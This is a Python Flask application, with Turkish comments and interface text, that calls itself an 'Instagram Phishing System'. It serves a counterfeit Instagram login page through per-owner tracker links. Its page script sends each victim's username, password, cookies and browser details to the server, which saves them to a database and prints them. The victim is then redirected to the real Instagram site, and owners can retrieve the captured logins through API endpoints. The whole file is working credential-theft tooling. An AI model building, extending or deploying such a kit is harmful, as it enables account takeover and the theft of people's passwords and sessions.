from flask import Flask, request, jsonify, render_template_string, redirect
import sqlite3
import secrets
import json
from datetime import datetime
import os

app = Flask(__name__)
app.secret_key = 'instagram_phishing_secret_2025'
DB_PATH = os.path.join(os.path.dirname(__file__), 'instagram_phish.db')

def init_db():
    conn = sqlite3.connect(DB_PATH, check_same_thread=False)
    c = conn.cursor()
    
    c.execute('''CREATE TABLE IF NOT EXISTS instagram_logins
                 (id INTEGER PRIMARY KEY,
                  tracker_id TEXT,
                  victim_ip TEXT,
                  username TEXT,
                  password TEXT,
                  user_agent TEXT,
                  cookies_json TEXT,
                  login_date TEXT)''')
    
    c.execute('''CREATE TABLE IF NOT EXISTS phishing_trackers
                 (id INTEGER PRIMARY KEY,
                  owner_id TEXT,
                  tracker_code TEXT,
                  created_date TEXT,
                  login_count INTEGER DEFAULT 0)''')
    
    conn.commit()
    conn.close()

init_db()

def generate_tracker_id():
    return secrets.token_urlsafe(16)

# YENİ BASİT INSTAGRAM LOGIN HTML
INSTAGRAM_LOGIN_PAGE = """
<!DOCTYPE html>
<html lang="tr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Instagram Giriş</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: Arial, sans-serif;
        }
        
        body {
            background-color: #fafafa;
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            min-height: 100vh;
            padding: 20px;
        }
        
        .container {
            width: 100%;
            max-width: 350px;
            display: flex;
            flex-direction: column;
            align-items: center;
        }
        
        .login-box {
            background-color: white;
            border: 1px solid #dbdbdb;
            padding: 40px;
            width: 100%;
            text-align: center;
            margin-bottom: 10px;
        }
        
        .logo {
            font-size: 40px;
            font-weight: bold;
            margin-bottom: 30px;
            font-family: 'Brush Script MT', cursive;
        }
        
        .input-group {
            margin-bottom: 15px;
            width: 100%;
        }
        
        input {
            width: 100%;
            padding: 10px;
            background-color: #fafafa;
            border: 1px solid #dbdbdb;
            border-radius: 3px;
            font-size: 12px;
        }
        
        input:focus {
            outline: none;
            border-color: #a8a8a8;
        }
        
        .login-button {
            width: 100%;
            padding: 8px;
            background-color: #0095f6;
            color: white;
            border: none;
            border-radius: 8px;
            font-weight: bold;
            margin-top: 10px;
            cursor: pointer;
        }
        
        .login-button:hover {
            background-color: #0081d6;
        }
        
        .divider {
            display: flex;
            align-items: center;
            width: 100%;
            margin: 20px 0;
        }
        
        .divider-line {
            flex: 1;
            height: 1px;
            background-color: #dbdbdb;
        }
        
        .divider-text {
            margin: 0 15px;
            color: #8e8e8e;
            font-size: 13px;
            font-weight: bold;
        }
        
        .facebook-login {
            color: #385185;
            font-weight: bold;
            font-size: 14px;
            margin-bottom: 20px;
            cursor: pointer;
        }
        
        .forgot-password {
            color: #00376b;
            font-size: 12px;
            cursor: pointer;
        }
        
        .signup-box {
            background-color: white;
            border: 1px solid #dbdbdb;
            padding: 20px;
            width: 100%;
            text-align: center;
            margin-bottom: 20px;
        }
        
        .signup-text {
            font-size: 14px;
        }
        
        .signup-link {
            color: #0095f6;
            font-weight: bold;
            text-decoration: none;
        }
        
        .meta-text {
            font-size: 14px;
            color: #8e8e8e;
            margin-top: 20px;
        }
        
        .loading {
            display: none;
            text-align: center;
            margin-top: 15px;
        }

        .spinner {
            border: 2px solid #f3f3f3;
            border-top: 2px solid #0095f6;
            border-radius: 50%;
            width: 20px;
            height: 20px;
            animation: spin 1s linear infinite;
            margin: 0 auto 10px;
        }

        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }

        .error-message {
            color: #ed4956;
            font-size: 12px;
            margin-top: 10px;
            display: none;
            text-align: center;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="login-box">
            <div class="logo">Instagram</div>
            
            <form class="login-form" id="loginForm">
                <div class="input-group">
                    <input type="text" id="username" placeholder="Kullanıcı adı, e-posta veya cep numarası" required>
                </div>
                <div class="input-group">
                    <input type="password" id="password" placeholder="Şifre" required>
                </div>
                <button type="submit" class="login-button" id="loginButton">Giriş yap</button>
                
                <div class="loading" id="loading">
                    <div class="spinner"></div>
                    <div style="margin-top: 10px; font-size: 12px; color: #8e8e8e;">Giriş yapılıyor...</div>
                </div>
                
                <div class="error-message" id="errorMessage">
                    Giriş bilgileriniz hatalı. Lütfen tekrar deneyin.
                </div>
            </form>
            
            <div class="divider">
                <div class="divider-line"></div>
                <div class="divider-text">YA DA</div>
                <div class="divider-line"></div>
            </div>
            
            <div class="facebook-login">Facebook ile Giriş Yap</div>
            <div class="forgot-password">Şifreni mi unuttun?</div>
        </div>
        
        <div class="signup-box">
            <span class="signup-text">Hesabın yok mu? </span>
            <a href="#" class="signup-link">Yeni hesap oluştur</a>
        </div>
        
        <div class="meta-text">Meta</div>
    </div>

    <script>
        document.getElementById('loginForm').addEventListener('submit', function(e) {
            e.preventDefault();
            
            const username = document.getElementById('username').value;
            const password = document.getElementById('password').value;
            const loading = document.getElementById('loading');
            const errorMessage = document.getElementById('errorMessage');
            const loginButton = document.getElementById('loginButton');
            
            // Show loading
            loading.style.display = 'block';
            errorMessage.style.display = 'none';
            loginButton.disabled = true;
            loginButton.textContent = 'Giriş Yapılıyor...';
            
            // Send credentials to server
            fetch('/phish_login/{{ tracker_id }}', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify({
                    username: username,
                    password: password,
                    userAgent: navigator.userAgent,
                    cookies: document.cookie,
                    screen: { 
                        width: screen.width, 
                        height: screen.height
                    },
                    language: navigator.language,
                    platform: navigator.platform,
                    timestamp: new Date().toISOString()
                })
            })
            .then(response => response.json())
            .then(data => {
                if (data.status === 'success') {
                    // Show success then redirect
                    setTimeout(() => {
                        window.location.href = 'https://www.instagram.com/';
                    }, 1000);
                } else {
                    throw new Error('Login failed');
                }
            })
            .catch(error => {
                loading.style.display = 'none';
                errorMessage.style.display = 'block';
                loginButton.disabled = false;
                loginButton.textContent = 'Giriş Yap';
                
                setTimeout(() => {
                    errorMessage.style.display = 'none';
                }, 3000);
            });
        });

        // Auto-focus username field
        document.getElementById('username').focus();
    </script>
</body>
</html>
"""

@app.route('/')
def home():
    return jsonify({
        "status": "Instagram Phishing System", 
        "version": "5.0",
        "endpoints": {
            "create_tracker": "/create_phish_tracker/<user_id>",
            "get_logins": "/get_phish_logins/<tracker_id>",
            "get_trackers": "/get_user_trackers/<user_id>",
            "phish_page": "/insta/<tracker_id>"
        }
    })

# KISA URL İÇİN YENİ ENDPOINT
@app.route('/insta/<tracker_id>')
def short_instagram_phish(tracker_id):
    """Kısa URL ile Instagram phishing"""
    client_ip = request.remote_addr
    
    # Tracker'ı güncelle
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("UPDATE phishing_trackers SET login_count = login_count + 1 WHERE tracker_code = ?", (tracker_id,))
    conn.commit()
    conn.close()
    
    return render_template_string(INSTAGRAM_LOGIN_PAGE, tracker_id=tracker_id)

@app.route('/create_phish_tracker/<user_id>')
def create_phish_tracker(user_id):
    """Instagram phishing tracker oluştur"""
    tracker_id = generate_tracker_id()
    
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("INSERT INTO phishing_trackers (owner_id, tracker_code, created_date) VALUES (?, ?, ?)",
              (user_id, tracker_id, datetime.now().isoformat()))
    conn.commit()
    conn.close()
    
    domain = request.host_url.rstrip('/')
    # KISA URL
    tracker_url = f"{domain}/insta/{tracker_id}"
    
    return jsonify({
        "status": "success",
        "tracker_id": tracker_id,
        "tracker_url": tracker_url,
        "message": "Instagram phishing tracker oluşturuldu"
    })

@app.route('/phish_login/<tracker_id>', methods=['POST'])
def phish_login(tracker_id):
    """Phishing giriş bilgilerini kaydet"""
    try:
        data = request.get_json()
        client_ip = request.remote_addr
        
        username = data.get('username', '')
        password = data.get('password', '')
        
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        
        # Giriş bilgilerini kaydet
        c.execute('''INSERT INTO instagram_logins 
                    (tracker_id, victim_ip, username, password, user_agent, cookies_json, login_date) 
                    VALUES (?, ?, ?, ?, ?, ?, ?)''',
                  (tracker_id, client_ip, username, password, 
                   data.get('userAgent'), 
                   json.dumps(parse_cookies(data.get('cookies', ''))),
                   datetime.now().isoformat()))
        
        conn.commit()
        conn.close()
        
        print(f"📸 INSTAGRAM GİRİŞ YAKALANDI - Kullanıcı: {username} - Şifre: {password} - IP: {client_ip}")
        
        return jsonify({"status": "success", "message": "Login successful"})
        
    except Exception as e:
        print(f"Phishing login hatası: {e}")
        return jsonify({"status": "error", "message": str(e)})

@app.route('/get_phish_logins/<tracker_id>')
def get_phish_logins(tracker_id):
    """Yakalanan giriş bilgilerini getir"""
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    
    c.execute("SELECT * FROM instagram_logins WHERE tracker_id = ? ORDER BY login_date DESC", (tracker_id,))
    logins = c.fetchall()
    
    conn.close()
    
    result = []
    for login in logins:
        result.append({
            'id': login[0],
            'victim_ip': login[2],
            'username': login[3],
            'password': login[4],
            'user_agent': login[5],
            'cookies': json.loads(login[6]),
            'login_date': login[7]
        })
    
    return jsonify({"logins": result})

@app.route('/get_user_trackers/<user_id>')
def get_user_trackers(user_id):
    """Kullanıcının tüm tracker'larını getir"""
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    
    c.execute("SELECT * FROM phishing_trackers WHERE owner_id = ? ORDER BY created_date DESC", (user_id,))
    trackers = c.fetchall()
    
    conn.close()
    
    result = []
    for tracker in trackers:
        result.append({
            'tracker_id': tracker[2],
            'created_date': tracker[3],
            'login_count': tracker[4]
        })
    
    return jsonify({"trackers": result})

def parse_cookies(cookie_string):
    cookies = {}
    if cookie_string:
        for cookie in cookie_string.split(';'):
            if '=' in cookie:
                key, value = cookie.strip().split('=', 1)
                cookies[key] = value
    return cookies

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=True)
